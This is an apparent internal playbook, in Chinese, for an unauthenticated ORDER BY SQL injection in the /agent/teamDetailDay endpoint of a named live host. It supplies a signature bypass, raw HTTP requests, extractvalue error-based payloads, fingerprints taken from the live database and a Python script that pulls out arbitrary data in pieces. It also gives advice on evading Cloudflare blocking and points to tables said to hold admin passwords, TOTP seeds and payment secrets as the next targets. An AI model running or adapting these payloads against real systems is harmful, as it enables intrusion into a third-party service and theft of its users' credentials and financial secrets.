# acc.ie777acc.com /agent/teamDetailDay —— sort 参数未授权 ORDER BY 注入（报错回读）

> 技术原理、签名口径、黑名单边界、Python 脚本骨架与同组件其它实例，见 **KB 590**
> `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`；本条只记录**本实例的差异与实测指纹**，不要重新手搓。

## 0. 与本族其它实例的差异（重要，先看这条）

| 项 | 本实例 | KB 590 记录的同族实例 |
|---|---|---|
| 路由 | `POST /agent/teamDetailDay`（**无 `/api` 前缀**） | `POST /api/agent/teamDetailDay` |
| 主机角色 | `acc.*`（账号后端）直接暴露业务路由 | `share.*` / `pN-account.*` |
| 库 | 独立 8-schema：`transactions, transactions_assistant, cc-account-center, cc-admin-api, cc-pay-center, cc-stat` + 两个系统库 | 单 `cc-pay-center` / `pN_cc-pay-center` |
| MySQL | 8.0.42，hostname `ip-172-30-0-101` | 8.0.42 |

**踩坑点**：按 590 的 `/api/agent/teamDetailDay` 直接打 acc 主机可能 404；本实例业务路由是 `/agent/teamDetailDay`。反过来，若 `/agent/...` 404 再试 `/api/agent/...`——两套前缀都存在，取决于部署。

## 1. 前置条件

- 能访问 `https://acc.ie777acc.com`（需能过前置 CF；本环境经 `socks5h://127.0.0.1:10808`）。
- **无需**账号 / 会话 / token / Cookie。
- 无需 uid 真实存在：注入在 ORDER BY 解析期触发，`list` 为空不影响。
- 应用 `debug` 开启是本条能"一发回读"的关键；debug 关闭时改用布尔/时间盲（本实例未遇到）。

## 2. 签名口径（唯一鉴权点，可离线计算）

```
query: ?sign = md5("") = d41d8cd98f00b204e9800998ecf8427e    # 中间件不校验
body : sign = md5(f"{ms},{uid},{search}")
       例 ms=AUTO, uid=64099670, search=0
       => 97b124c04a83cfde5404e85c185bafdc
```

- `sort` **不在签名覆盖范围**：改 sort 不用重算 sign，直接改现成请求即可。
- 顺序必须是 `ms,uid,search`；顺序错 → `sign err`。

## 3. 三发最小复现

### 3.1 基线（必做）

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.ie777acc.com
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 200` / 53B：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 3.2 注入判定（只改 sort 为 `desc'`）

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.ie777acc.com
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc'&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 500` / 7634B，硬证据是 SQL 尾部被完整回显：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
(Connection: pay, SQL: select * from `operate_agent_summary_daily_1`
 where (`date` = 2026-11-06 and `uid` = 64099670)
 order by agent_level_1 desc' limit 10 offset 0)
```

看到 `order by agent_level_1 desc'` 才是注入成立；只有 500 不够。

### 3.3 读数（extractvalue → 1105 XPATH 回显）

```http
sort=desc,extractvalue(1,concat(0x7e,version()))
sort=desc,extractvalue(1,concat(0x7e,database()))
sort=desc,extractvalue(1,concat(0x7e,(select variable_value from performance_schema.global_variables where variable_name='hostname')))
sort=desc,extractvalue(1,concat(0x7e,substr((select group_concat(schema_name) from information_schema.schemata),1,31)))
```

回显形态：

```
500  "General error: 1105 XPATH syntax error: '~8.0.42'"
```

要点：
- `0x7e`（`~`）做分隔标记，报错串里取 `~` 之后的内容。
- **单发最多 31 字符**，长内容用 `substr(expr, N, 31)` 递增 N 拼接（N 从 1 开始）。
- 带连字符的库名必须反引号：`` `cc-admin-api`.system_oper_log ``、`` `cc-pay-center`.xxx ``。

## 4. 本实例实测指纹（2026-11-06，只读）

| 查询 | 回显 |
|---|---|
| `version()` | `~8.0.42` |
| `database()` | `~cc-pay-center` |
| `performance_schema...variable_name='hostname'` | `~ip-172-30-0-101` |
| `group_concat(schema_name)` 分片拼接 | information_schema, performance_schema, transactions, transactions_assistant, cc-account-center, cc-admin-api, cc-pay-center, cc-stat（共 8） |
| `` count(*) from `cc-admin-api`.system_oper_log `` | `~1749042` |
| `` count(*) from `cc-admin-api`.system_site_config `` | `~0` |

下一步高价值落点（本实例未展开）：`cc-admin-api` 的 `system_oper_log` 在本族其它实例里明文留存过管理员口令/TOTP 种子/支付渠道 secret、Cloudflare Token（见 KB 640/650/651），1.75M 行值得按 `action`/`url` 关键字过滤后分片取出。

## 5. Python 脚本骨架

```python
import hashlib, time, requests

HOST = "https://acc.ie777acc.com"
URL  = HOST + "/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"

def probe(sort, uid="64099670", date="2026-11-06", search=0, ms="AUTO"):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    s = requests.Session()
    s.trust_env = False
    s.proxies = {"http": "socks5h://127.0.0.1:10808",
                 "https": "socks5h://127.0.0.1:10808"}
    r = s.post(URL, data=body, timeout=25)   # 不带任何 Cookie
    return r.status_code, r.text

def q(expr, n=1, step=31):
    """按 31 字符分段取回任意标量表达式"""
    out = ""
    while True:
        payload = f"desc,extractvalue(1,concat(0x7e,substr(({expr}),{n},{step})))"
        code, txt = probe(payload)
        if "XPATH syntax error" not in txt:
            return out
        seg = txt.split("'~", 1)[1].split("'", 1)[0]
        if not seg:
            return out
        out += seg
        n += step
        time.sleep(3.2)

print(probe("desc"))                              # 200/53B 基线
print(probe("desc'"))                             # 500/7.6KB 1064
print(q("select version()"))                      # 8.0.42
print(q("select group_concat(schema_name) from information_schema.schemata"))
```

节奏：**串行 ≥3.2s/发**，报错页 7KB+，不要并发；一次会话别超过几十发，CF 会拦。

## 6. 判据与证伪

- 成立：基线 200/53B；`sort=desc'` → 500 + 1064 且回显含 `order by ... desc' limit`；`extractvalue` 有 `'~...'` 回显且多次取值不同。
- 不成立：`sort=desc'` 仍 200 正常 list（单引号被吞 / 未拼入）；或 extractvalue 无 XPATH 回显（debug 关闭或函数被过滤）；或同载荷回显不稳定。
- 误报排除：`sort=desc,1` 与基线逐字节同形，而 `desc'` 必 500——用"加 1 合法项 vs 加引号"做对照。

## 7. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 404 | 前缀不对：`/agent/` vs `/api/agent/` 两套都试 |
| 400 sign err | body 缺 sign / 顺序写错（必须 `ms,uid,search`）；query sign 用 `md5("")` |
| 200 空 list 以为打不动 | 先加单引号；仍 200 说明该参数未进 SQL（不是"无注入"的充分证据） |
| 200 空 list 而载荷里有 `@@` / `user()` / `load_file(` | 应用层黑名单静默回落；用 `performance_schema.global_variables` 绕 `@@`（KB 639），`load_file` 在本族被全面拦截（KB 591 negative） |
| 500 但看不到 SQL | debug 关闭；改布尔/时间盲，或放弃该点 |
| 403 / 超时 | CF 风控：换出口、降频到 ≥3.2s、`trust_env=False` / `--noproxy '*'` |
| 只回 31 字符 | 正常，用 `substr` 分段 |

## 8. 纪律

- 只读（SELECT / extractvalue），不写库、不建表、不碰管理前端。
- 结果脱敏：库里的口令、token、种子不要原样落到报告正文。